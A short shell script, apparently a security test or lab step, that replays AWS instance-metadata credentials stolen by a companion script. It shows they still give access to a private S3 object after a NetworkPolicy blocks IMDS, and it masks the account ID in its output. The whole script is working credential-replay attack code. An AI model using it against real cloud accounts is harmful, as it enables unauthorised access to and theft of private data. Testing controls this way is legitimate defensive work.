# Replays credentials saved by steal-imds.sh after the NetworkPolicy has blocked IMDS. Prints no secret.
# Needs BUCKET and PRIVATE_KEY.
export HOME=/tmp AWS_DEFAULT_REGION="${AWS_DEFAULT_REGION:-ap-southeast-1}" AWS_PAGER=""
sleep 20
f=/shared/c.json
export AWS_ACCESS_KEY_ID=$(sed -n 's/.*"AccessKeyId" *: *"\([^"]*\)".*/\1/p' $f)
export AWS_SECRET_ACCESS_KEY=$(sed -n 's/.*"SecretAccessKey" *: *"\([^"]*\)".*/\1/p' $f)
export AWS_SESSION_TOKEN=$(sed -n 's/.*"Token" *: *"\([^"]*\)".*/\1/p' $f)
echo "[steal-aws] identity-role: $(aws sts get-caller-identity --query Arn --output text 2>&1 | sed -E 's#.*assumed-role/([^/]+)/.*#\1#' | sed -E 's/[0-9]{12}/<acct>/g' | head -c 100)"
echo "[steal-aws] head private object with stolen creds: $(aws s3api head-object --bucket "$BUCKET" --key "$PRIVATE_KEY" --query ContentLength --output text 2>&1 | head -c 100 | tr -d '\n')"
